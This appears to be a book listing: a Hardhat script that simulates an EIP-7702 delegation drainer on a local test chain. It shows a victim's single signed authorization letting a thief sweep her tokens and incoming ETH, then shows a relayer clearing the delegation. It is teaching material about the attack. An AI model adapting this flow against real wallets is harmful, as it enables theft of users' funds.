// Listing 2.2: one malicious authorization, and what it costs the victim.
// Usage: npx hardhat run scripts/sweeper-demo.ts
import { network } from "hardhat";
import { HDNodeWallet, ZeroAddress, formatEther, parseEther } from "ethers";

const { ethers } = await network.getOrCreate();
const [funder, thief, relayer, friend] = await ethers.getSigners();
// The victim signs locally, so she is a wallet built from the test mnemonic.
const MNEMONIC = "test test test test test test test test test test test junk";
const victim = HDNodeWallet.fromPhrase(MNEMONIC, undefined, "m/44'/60'/0'/0/9")
  .connect(ethers.provider);

const token = await ethers.deployContract("DemoToken",
  [victim.address, parseEther("1000")]);
const sweeper = await ethers.deployContract("Sweeper", [thief.address], funder);
// Start the victim with exactly 5 ETH.
await ethers.provider.send("hardhat_setBalance", [victim.address, "0x4563918244F40000"]);

const show = async (label: string, who: string) => {
  const eth = formatEther(await ethers.provider.getBalance(who));
  const dem = formatEther(await token.balanceOf(who));
  console.log(`${label.padEnd(22)} ${eth} ETH, ${dem} DEMO`);
};
await show("victim before", victim.address);
const thiefStart = await ethers.provider.getBalance(thief.address);

// 1. A "free gas upgrade" page asks the victim to sign one authorization.
const auth = await victim.authorize({ address: await sweeper.getAddress() });
console.log(`authorization          target ${auth.address}, chainId ${auth.chainId}`);
await (await relayer.sendTransaction({
  type: 4, to: victim.address, authorizationList: [auth],
})).wait();
console.log(`victim code            ${await ethers.provider.getCode(victim.address)}`);

// 2. The thief, not the victim, calls sweep on the victim's address.
const asSweeper = sweeper.attach(victim.address) as typeof sweeper;
const sweepTx = await asSweeper.connect(thief).sweep([await token.getAddress()]);
const rcpt = await sweepTx.wait();
console.log(`sweep sent by thief    gasUsed ${rcpt!.gasUsed}`);
await show("victim after", victim.address);
const stolen = formatEther(await token.balanceOf(thief.address));
console.log(`thief received tokens  ${stolen} DEMO`);

// 3. A friend sends the victim 1 ETH. It never stays.
const gift = await friend.sendTransaction({ to: victim.address, value: parseEther("1") });
await gift.wait();
await show("victim after gift", victim.address);
const gained = (await ethers.provider.getBalance(thief.address)) - thiefStart;
console.log(`thief ETH gained       ${formatEther(gained)} ETH (minus its gas)`);

// 4. The victim tries to clear the delegation herself, with no ETH for gas.
const clear = await victim.authorize({ address: ZeroAddress });
try {
  await victim.sendTransaction({
    type: 4, to: victim.address, authorizationList: [clear],
  });
  console.log("victim's own clear tx  sent");
} catch (e) {
  const msg = (e as Error).message.split(". ")[0] + ".";
  console.log(`victim's own clear tx  rejected: ${msg}`);
}
// 5. A helper pays the gas for the same signed authorization.
await (await relayer.sendTransaction({
  type: 4, to: victim.address, authorizationList: [clear],
})).wait();
const codeNow = await ethers.provider.getCode(victim.address);
console.log(`after helper clears    code ${codeNow}`);
